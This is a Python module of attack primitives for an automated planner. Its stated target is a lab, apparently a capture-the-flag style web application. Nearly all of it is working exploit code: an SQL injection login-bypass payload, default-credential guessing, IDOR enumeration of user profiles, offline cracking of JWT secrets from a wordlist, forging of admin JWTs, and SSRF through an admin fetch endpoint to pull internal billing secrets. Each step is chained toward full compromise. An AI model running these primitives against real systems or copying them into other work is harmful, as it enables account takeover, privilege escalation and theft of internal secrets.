"""Attack primitives. Each one declares what it NEEDS (facts) and what it can PRODUCE (facts).

The planner only sees those declarations; `run()` does the real HTTP work against the lab and
returns the facts it actually proved, plus a Python snippet that replays the step deterministically.
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Callable

import httpx

WORDLIST = Path(__file__).with_name("wordlist.txt")


@dataclass
class Finding:
    title: str
    severity: str     # info | low | medium | high | critical
    evidence: str


@dataclass
class Result:
    success: bool
    facts: dict[str, Any] = field(default_factory=dict)
    finding: Finding | None = None
    note: str = ""
    snippet: list[str] = field(default_factory=list)


@dataclass
class Action:
    name: str
    requires: tuple[str, ...]
    provides: tuple[str, ...]
    cost: int
    fn: Callable[[httpx.Client, dict], Result]

    def run(self, client: httpx.Client, facts: dict) -> Result:
        try:
            return self.fn(client, facts)
        except httpx.HTTPError as e:
            return Result(False, note=f"http error: {e}")


# --------------------------------------------------------------------------- JWT helpers
def b64(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def unb64(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def jwt_sign(claims: dict, secret: str) -> str:
    h = b64(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    p = b64(json.dumps(claims).encode())
    return f"{h}.{p}.{b64(hmac.new(secret.encode(), f'{h}.{p}'.encode(), hashlib.sha256).digest())}"


def jwt_crack(token: str, words: list[str]) -> str | None:
    h, p, s = token.split(".")
    sig, msg = unb64(s), f"{h}.{p}".encode()
    for w in words:
        if hmac.compare_digest(hmac.new(w.encode(), msg, hashlib.sha256).digest(), sig):
            return w
    return None


def bearer(tok: str) -> dict:
    return {"Authorization": f"Bearer {tok}"}


# --------------------------------------------------------------------------- actions
def recon_robots(c, f):
    r = c.get("/robots.txt")
    paths = [l.split(":", 1)[1].strip() for l in r.text.splitlines() if l.lower().startswith("disallow:")]
    facts = {}
    if "/debug/config" in paths:
        facts["path.debug"] = "/debug/config"
    if "/api/spec" in paths:
        facts["path.spec"] = "/api/spec"
    return Result(bool(facts), facts, Finding("robots.txt reveals hidden paths", "info", ", ".join(paths)) if facts else None,
                  snippet=['r = c.get("/robots.txt"); assert "/debug/config" in r.text'])


def read_spec(c, f):
    eps = c.get(f["path.spec"]).json().get("endpoints", [])
    facts = {}
    for ep, key in [("POST /api/register", "ep.register"), ("POST /api/login", "ep.login"),
                    ("GET /api/users/{id}", "ep.users"), ("GET /api/admin/fetch?url=", "ep.admin_fetch")]:
        if ep in eps:
            facts[key] = ep.split(" ")[1]
    return Result(bool(facts), facts, snippet=[f'assert "GET /api/admin/fetch?url=" in c.get("{f["path.spec"]}").json()["endpoints"]'])


def probe_debug(c, f):
    r = c.get(f["path.debug"])
    if r.status_code != 200:
        return Result(False, note=f"status {r.status_code}")
    cfg = r.json()
    facts = {}
    for name, url in cfg.get("upstreams", {}).items():
        facts[f"internal.{name}"] = url
    alg = cfg.get("jwt", {}).get("alg")
    if alg:
        facts["jwt.alg"] = alg
    return Result(True, facts, Finding("Exposed debug endpoint leaks internal topology", "low",
                                       f"GET {f['path.debug']} -> upstreams={cfg.get('upstreams')}, jwt.alg={alg}"),
                  snippet=[f'cfg = c.get("{f["path.debug"]}").json()',
                           'facts["internal.billing"] = cfg["upstreams"]["billing"]'])


def sqli_login_bypass(c, f):
    r = c.post(f["ep.login"], json={"username": "admin' OR '1'='1' -- ", "password": "x"})
    if r.status_code == 200:
        return Result(True, {"creds.admin_jwt": r.json()["token"]},
                      Finding("SQL injection login bypass", "critical", "' OR '1'='1"))
    return Result(False, note=f"login returned {r.status_code}: not injectable")


def default_admin_creds(c, f):
    for user, pw in [("admin", "admin"), ("admin", "password"), ("root", "root")]:
        r = c.post(f["ep.login"], json={"username": user, "password": pw})
        if r.status_code == 200:
            return Result(True, {"creds.admin_jwt": r.json()["token"]},
                          Finding("Default admin credentials", "critical", f"{user}/{pw}"))
    return Result(False, note="no default credentials accepted")


def register_login(c, f):
    creds = {"username": "apc-probe", "password": "apc-probe-pw-1"}
    c.post(f["ep.register"], json=creds)
    tok = c.post(f["ep.login"], json=creds).json()["token"]
    return Result(True, {"creds.user_jwt": tok, "jwt.alg": json.loads(unb64(tok.split(".")[0]))["alg"]},
                  snippet=[f'c.post("{f["ep.register"]}", json={creds!r})',
                           f'facts["user_jwt"] = c.post("{f["ep.login"]}", json={creds!r}).json()["token"]'])


def idor_enum(c, f):
    me = json.loads(unb64(f["creds.user_jwt"].split(".")[1]))["sub"]
    found = {}
    for uid in range(1, 11):
        if uid == me:
            continue
        r = c.get(f"/api/users/{uid}", headers=bearer(f["creds.user_jwt"]))
        if r.status_code == 200:
            found[uid] = r.json()
    admins = [u for u in found.values() if u.get("role") == "admin"]
    if not found:
        return Result(False, note="no foreign profiles readable")
    facts = {"idor.users": found}
    if admins:
        facts["admin.user_id"] = admins[0]["id"]
    return Result(True, facts, Finding("IDOR: any user can read any profile", "medium",
                                       f"user {me} read profiles {sorted(found)}; admin id={facts.get('admin.user_id')}"),
                  snippet=[f'u = c.get("/api/users/{facts.get("admin.user_id")}", headers=bearer(facts["user_jwt"])).json()',
                           'assert u["role"] == "admin"; facts["admin_id"] = u["id"]'])


def crack_jwt(c, f):
    if f.get("jwt.alg") != "HS256":
        return Result(False, note="not an HMAC token")
    words = WORDLIST.read_text().split()
    secret = jwt_crack(f["creds.user_jwt"], words)
    if not secret:
        return Result(False, note=f"secret not in {len(words)}-word list")
    return Result(True, {"jwt.secret": secret}, Finding("JWT signed with a dictionary word", "high",
                                                        f"HS256 secret = {secret!r} (cracked offline, {len(words)} guesses max)"),
                  snippet=[f'SECRET = {secret!r}   # cracked offline from the user token',
                           'assert jwt_sign(json.loads(unb64(facts["user_jwt"].split(".")[1])), SECRET) == facts["user_jwt"]'])


def forge_admin(c, f):
    tok = jwt_sign({"sub": f["admin.user_id"], "role": "admin"}, f["jwt.secret"])
    me = c.get("/api/me", headers=bearer(tok))
    if me.status_code != 200 or me.json().get("role") != "admin":
        return Result(False, note="forged token rejected")
    return Result(True, {"creds.admin_jwt": tok}, Finding("Privilege escalation via forged JWT", "high",
                                                         "/api/me accepted forged {'role': 'admin'}"),
                  snippet=['facts["admin_jwt"] = jwt_sign({"sub": facts["admin_id"], "role": "admin"}, SECRET)',
                           'assert c.get("/api/me", headers=bearer(facts["admin_jwt"])).json()["role"] == "admin"'])


def ssrf_internal(c, f):
    target = f["internal.billing"].rstrip("/") + "/internal/secrets"
    r = c.get(f["ep.admin_fetch"].split("?")[0], params={"url": target}, headers=bearer(f["creds.admin_jwt"]))
    if r.status_code != 200 or r.json().get("status") != 200:
        return Result(False, note=f"ssrf failed: {r.status_code}")
    body = json.loads(r.json()["body"])
    return Result(True, {"goal.internal_secrets": body}, Finding("SSRF to internal billing service", "critical",
                                                                f"GET {target} via gateway -> keys {sorted(body)}"),
                  snippet=['r = c.get("/api/admin/fetch", params={"url": facts["internal.billing"] + "/internal/secrets"},',
                           '          headers=bearer(facts["admin_jwt"]))',
                           'loot = json.loads(r.json()["body"]); print("LOOT:", loot)', 'assert "flag" in loot'])


ACTIONS = [
    Action("recon_robots", ("target",), ("path.debug", "path.spec"), 1, recon_robots),
    Action("read_spec", ("path.spec",), ("ep.register", "ep.login", "ep.users", "ep.admin_fetch"), 1, read_spec),
    Action("probe_debug", ("path.debug",), ("internal.billing", "jwt.alg"), 1, probe_debug),
    Action("sqli_login_bypass", ("ep.login",), ("creds.admin_jwt",), 1, sqli_login_bypass),
    Action("default_admin_creds", ("ep.login",), ("creds.admin_jwt",), 1, default_admin_creds),
    Action("register_login", ("ep.register", "ep.login"), ("creds.user_jwt", "jwt.alg"), 2, register_login),
    Action("idor_enum", ("creds.user_jwt", "ep.users"), ("admin.user_id",), 2, idor_enum),
    Action("crack_jwt", ("creds.user_jwt", "jwt.alg"), ("jwt.secret",), 3, crack_jwt),
    Action("forge_admin", ("jwt.secret", "admin.user_id"), ("creds.admin_jwt",), 2, forge_admin),
    Action("ssrf_internal", ("creds.admin_jwt", "ep.admin_fetch", "internal.billing"), ("goal.internal_secrets",), 2,
           ssrf_internal),
]
